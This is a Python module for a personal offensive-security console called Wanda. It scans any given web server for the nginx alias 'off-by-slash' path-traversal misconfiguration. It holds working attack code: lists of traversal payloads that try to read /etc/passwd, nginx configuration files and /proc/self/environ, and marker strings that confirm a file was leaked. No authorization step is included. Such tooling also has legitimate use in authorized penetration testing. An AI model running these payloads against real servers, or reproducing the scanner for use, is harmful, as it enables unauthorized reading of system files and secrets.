# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_nginx_offby.py — NEW FILE. nginx alias off-by-slash traversal.
import urllib.parse
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_nginx_offby",
    "category": "web",
    "description": "nginx off-by-slash — alias traversal vulnerability",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "CUSTOM_PATH": "",       # manual path if known (e.g. /static/)
    "CHECK_COMMON": "yes",
}
REQUIRED = ["TARGET"]

# Common paths that often have alias misconfig (off-by-slash)
COMMON_PATHS = [
    "/static/", "/assets/", "/images/", "/img/", "/img/static/",
    "/uploads/", "/files/", "/media/", "/js/", "/css/", "/fonts/",
    "/download/", "/downloads/", "/public/", "/content/",
]

# Traversal payloads
TRAVERSAL_PAYLOADS = [
    "../etc/passwd",
    "..%2fetc%2fpasswd",
    "..%2Fetc%2Fpasswd",
    "../conf/app.conf",     # nginx config
    "../conf/nginx.conf",
    "../sites-available/default",
    "../sites-enabled/default",
    "../etc/nginx/nginx.conf",
    "../etc/nginx/conf.d/default.conf",
    "../proc/self/environ",
]

# Markers indicating successful traversal
MARKERS = [
    "root:x:0:0", "daemon:x:",
    "[extensions]",            # win.ini
    "nginx",                   # nginx.conf content
    "server_name",
    "listen ",
    "worker_processes",
    "user ",                   # nginx config
    "PATH=",                   # /proc/self/environ
]


def _detect_alias_misconfig(client, target):
    """Detect if there are likely alias paths by response differences."""
    results = []
    for path in COMMON_PATHS:
        url = target.rstrip("/") + path
        r = client.get(url, timeout=6)
        if not r.ok:
            continue
        if r.status == 200 and len(r.body) > 50:
            results.append((path, r.status, len(r.body)))
        elif r.status == 403:
            results.append((path, r.status, len(r.body)))
    return results


def _test_path(client, base_url, prefix, payload, findings):
    url = base_url.rstrip("/") + prefix + payload
    r = client.get(url, timeout=8)
    if not r.ok:
        return False
    low = (r.body or "").lower()
    for m in MARKERS:
        if m.lower() in low:
            found(f"NGINX OFF-BY-SLASH: {url}")
            warn(f"  marker: {m}")
            if findings:
                findings.add_vuln({
                    "type": "nginx_offby_slash",
                    "url": url,
                    "detail": f"prefix={prefix} payload={payload} marker={m}",
                }, severity="HIGH")
            return True
    return False


def run(options, findings=None):
    target = options["TARGET"].strip()
    if not target.startswith("http"):
        target = "http://" + target
    custom_path = options.get("CUSTOM_PATH", "").strip()
    check_common = options.get("CHECK_COMMON", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("NGINX OFF-BY-SLASH")
    info(f"Target: {target}")

    # first: check if nginx is the server
    r0 = client.get(target, timeout=8)
    if not r0.ok:
        err(f"cannot reach target: {r0.error}")
        return
    server = r0.headers.get("Server", "?")
    info(f"Server: {server}")
    if "nginx" not in server.lower():
        warn("Server header doesn't say nginx — still testing paths")

    # determine paths to test
    paths_to_test = []
    if custom_path:
        paths_to_test = [custom_path]
        info(f"using custom path: {custom_path}")
    elif check_common:
        info("scanning common paths for alias misconfig...")
        hits = _detect_alias_misconfig(client, target)
        if hits:
            info(f"found {len(hits)} accessible path(s):")
            for path, status, size in hits[:15]:
                print(f"  {C.CYAN}{path}{C.RESET}  status={status} size={size}")
                paths_to_test.append(path)
        else:
            info("no accessible paths found — trying common paths anyway")
            paths_to_test = COMMON_PATHS[:10]

    divider()
    info(f"testing {len(paths_to_test)} path(s) x {len(TRAVERSAL_PAYLOADS)} payload(s)")
    total_hits = 0

    for prefix in paths_to_test:
        for payload in TRAVERSAL_PAYLOADS:
            if _test_path(client, target, prefix, payload, findings):
                total_hits += 1
                break

    divider()
    if total_hits:
        success(f"nginx off-by-slash — {total_hits} path(s) vulnerable")
    else:
        info("no nginx off-by-slash vulnerability detected")
    info("note: requires nginx `alias` directive with missing trailing slash")
